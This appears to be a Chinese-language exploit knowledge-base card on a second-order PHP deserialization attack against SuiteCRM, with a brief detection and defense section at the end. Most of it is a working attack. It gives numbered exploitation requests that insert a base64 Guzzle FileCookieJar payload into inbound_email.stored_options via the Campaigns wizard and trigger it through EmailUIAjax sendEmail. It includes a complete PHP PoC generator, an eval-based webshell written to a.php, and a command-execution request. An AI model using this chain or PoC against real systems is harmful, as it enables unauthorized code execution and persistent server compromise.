---
id: web-php-deserialization-suitecrm-inbound-email-stored-options-unserialize-filecookiejar
title: SuiteCRM 存库二次反序列化：任意表插入 inbound_email.stored_options，EmailUIAjax sendEmail 以 fromAccount 取出并 unserialize，经 Guzzle FileCookieJar 析构落盘 WebShell
type: scenario
domain: web
path: web/php/deserialization
technique: db-stored-serialized-payload-triggered-unserialize-filecookiejar-webshell
tags:
- suitecrm
- php
- deserialization
- second-order
- pop-chain
- guzzle
- filecookiejar
- setcookie
- file-write
- webshell
- inbound-email
cve: []
severity: high
confidence: high
status: verified
created: '2026-12-14'
updated: '2026-12-14'
verification:
  verified_by: V1278
  verified_at: '2026-12-14T23:23:44+08:00'
  notes: 已对照原文与3张截图核对：stored_options 存库 payload 经 EmailUIAjax sendEmail 的 fromAccount 触发 unserialize(base64_decode)，FileCookieJar 析构在 Web 根写 a.php 与原文一致；原文未明确受影响版本，未设置 affected_versions；POP 链细节原文未展开，为通用 Guzzle gadget 说明。
url: /docs/web/php/deserialization/web-php-deserialization-suitecrm-inbound-email-stored-options-unserialize-filecookiejar/
draft: false
kb_aliases:
- SuiteCRM 反序列化 RCE
- inbound_email stored_options 反序列化
- EmailUIAjax sendEmail fromAccount
- SuiteCRM Guzzle FileCookieJar getshell
- 数据库存储 payload 二次反序列化
---

## 一句话结论

当目标同时存在“任意表写入”原语时，可把 `base64(serialize([GuzzleHttp\Cookie\FileCookieJar]))` 写入 `inbound_email.stored_options`，再请求 `module=Emails&action=EmailUIAjax&emailUIAction=sendEmail&fromAccount=<注入行 id>`；`getInboundMailerSettings()` 会把该列直接 `unserialize(base64_decode(...))`，触发 `FileCookieJar::__destruct → save → file_put_contents`，在 Web 目录写出含 PHP 代码的 Cookie JSON 文件从而执行任意代码。

## 原理

- **触发入口**：`modules/Emails/EmailUIAjax.php` 的 `sendEmail` 分支调用 `email2Send`，`email2Send` 调 `setMailer`，最终进入 `getInboundMailerSettings($user, $mailer_id, $ieId)`；`$ieId` 来自请求参数 `fromAccount`。
- **反序列化 sink**：该函数在 `!empty($ieId)` 分支执行 `SELECT stored_options FROM inbound_email WHERE id = '{$ieId}'`，取出行后 `$opts = unserialize(base64_decode($a['stored_options']))`——反序列化的是数据库里的一列，内容完全可由“任意表写入”原语控制，属于二次（存库）反序列化，请求里不需要携带任何序列化串。
- **为什么要包数组**：反序列化后代码还按数组取 `$opts['outbound_email']`；若顶层直接是对象，索引对象会报错中断，析构函数可能不会执行。因此 payload 用 `serialize(array(new FileCookieJar()))`，让 `unserialize` 返回数组，数组元素在脚本结束后正常析构。
- **POP 链**：`GuzzleHttp\Cookie\FileCookieJar::__destruct()` 执行 `$this->save($this->filename)`，`save()` 遍历 `cookies`，对满足 `shouldPersist` 的 `SetCookie` 取 `toArray()`（返回私有属性 `$data`），`json_encode` 后 `file_put_contents($filename, ...)`。令 `filename="a.php"`、`SetCookie::$data` 中 `Value` 为 `<?php eval($_GET[1]); ?>`、`Expires` 为真、`Discard` 为假，即写出内容为 `[{"Name":"a","Value":"<?php eval($_GET[1]); ?>","Expires":true,"Discard":false}]` 的 `a.php`（图 03）；JSON 包装不影响 PHP 解析执行其中的 PHP 标签。
- **投递原语**：利用 Campaigns/WizardNewsletterSave 的属性覆盖（`wiz_step1_table_name=inbound_email`、`wiz_step1_field_defs[stored_options]=1`、`wiz_step1_stored_options=<base64>`、`wiz_step1_new_with_id=1`、`wiz_step1_field_defs[id]=1`、`wiz_step1_id=2333`）插入一行；图 02 显示 `stored_options` 列即 base64 payload。`new_with_id` 用于让 `id` 固定可预期，供 `fromAccount` 引用。
- **为什么成立**：应用把数据库配置列当作可信的反序列化源，而同一系统里的另一个缺陷允许向该表写任意行；Guzzle 随框架（含 Laravel 系依赖）广泛存在，`FileCookieJar` 的析构落盘 gadget 不依赖命令执行函数，只需 PHP 进程对目标路径可写。

## 触发条件

- 存在任意表插入/写权限（本链用 SuiteCRM 的 Campaigns 向导属性覆盖，见关联卡）；或任何可向 `inbound_email.stored_options` 写入数据的入口。
- 目标应用包含 `EmailUIAjax` 的 `sendEmail` 动作，且 `fromAccount` 可传任意 `inbound_email.id`。
- `GuzzleHttp\Cookie\FileCookieJar/CookieJar/SetCookie` 可自动加载且未被反序列化白名单排除。
- Web 进程对写入目标路径有写权限（`filename` 为 Web 根下 `.php` 相对/绝对路径）。

## 利用步骤

1. 以任意已登录账号登录，取得会话。
2. 运行本地 PHP 生成 payload：`echo base64_encode(serialize(array(new GuzzleHttp\Cookie\FileCookieJar())));`，其中 `FileCookieJar` 的 `filename` 指向 Web 根下的 `a.php`，`cookies` 中加入数据为 PHP 代码的 `SetCookie`。
3. 向 `/index.php` 发送任意表插入请求，把 payload 写入 `inbound_email` 的 `stored_options` 列，并固定 `id=2333`（`module=Campaigns&action=WizardNewsletterSave&currentstep=1&wiz_step1_table_name=inbound_email&wiz_step1_field_defs[stored_options]=1&wiz_step1_stored_options=<base64>&wiz_step1_new_with_id=1&wiz_step1_field_defs[id]=1&wiz_step1_id=2333`）。
4. 请求触发端点：`/index.php?module=Emails&action=EmailUIAjax&emailUIAction=sendEmail&fromAccount=2333`；`getInboundMailerSettings()` 取出该行并反序列化，请求结束后 `FileCookieJar` 析构写文件。
5. 访问 `/a.php?1=system('id');`（或原文的 `eval($_GET[1])`）执行任意 PHP 代码。

## PoC

```php
<?php
namespace GuzzleHttp\Cookie{
    class FileCookieJar extends CookieJar
    {
        private $filename = "a.php";
        function __construct(){ $this->a(); }
    }
    class CookieJar{
        private $cookies;
        function a(){ $this->cookies[]= new SetCookie(); }
    }
    class SetCookie{
        private $data = [
            'Name'     => 'a',
            'Value'    => '<?php eval($_GET[1]); ?>',
            'Expires'=>true,
            'Discard'=>false,
        ];
    }
}
namespace{
    $s = array(new \GuzzleHttp\Cookie\FileCookieJar());
    echo base64_encode(serialize($s));
}
```

输出作为 `wiz_step1_stored_options` 的值插入；再访问 `?module=Emails&action=EmailUIAjax&emailUIAction=sendEmail&fromAccount=2333` 触发。原文复现结果：Web 根生成 `a.php`，内容为 `[{"Name":"a","Value":"<?php eval($_GET[1]); ?>","Expires":true,"Discard":false}]`。

## 变体与关联

- 前置原语见 [[web-php-suitecrm-campaigns-wizard-prefix-overwrite-arbitrary-insert]]（Campaigns 向导 `wiz_step1_table_name`/`field_defs` 属性覆盖）。
- FileCookieJar 析构落盘 gadget 的类结构细节见 [[web-php-deserialization-laravel918-guzzle-filecookiejar-save-file-write]]；同一 gadget 也可经 `phar://` 元数据触发（[[web-php-deserialization-showdoc-new-is-writeable-phar-guzzle-filecookiejar-webshell]]）。本卡的差异在入口：payload 存库，由业务接口按数据库列取出后再 `unserialize`，请求中无序列化串特征。
- 通用化：任何“数据库/配置列存序列化数据 + 存在写该列的次要缺陷”的组合都可套用此二次反序列化思路；审计时搜索 `unserialize(base64_decode(` 的库字段来源。
- 同一 `getInboundMailerSettings` 中 `$ieId` 被直接拼进 `SELECT ... WHERE id = '{$ieId}'`，还存在 SQL 注入面（原文未展开）。

## 检测与防御

- 禁止对数据库/配置中的字符串直接 `unserialize`，改用 JSON；必须用时以 `allowed_classes` 白名单排除 Guzzle Cookie 全系类。
- 修复任意表写入原语（向导属性覆盖白名单化），切断 payload 的投递链。
- 检测：`inbound_email.stored_options` 出现 base64 编码的 `O:`/`a:` 序列化串、写入后紧跟 `EmailUIAjax sendEmail` 请求；Web 根异常新增内容为 JSON Cookie 数组的 `.php` 文件。
- 加固：Web 目录禁止运行时写脚本文件，写盘目录移出 Web 根并禁止脚本解析；升级 SuiteCRM 与 Guzzle 至修复版本。
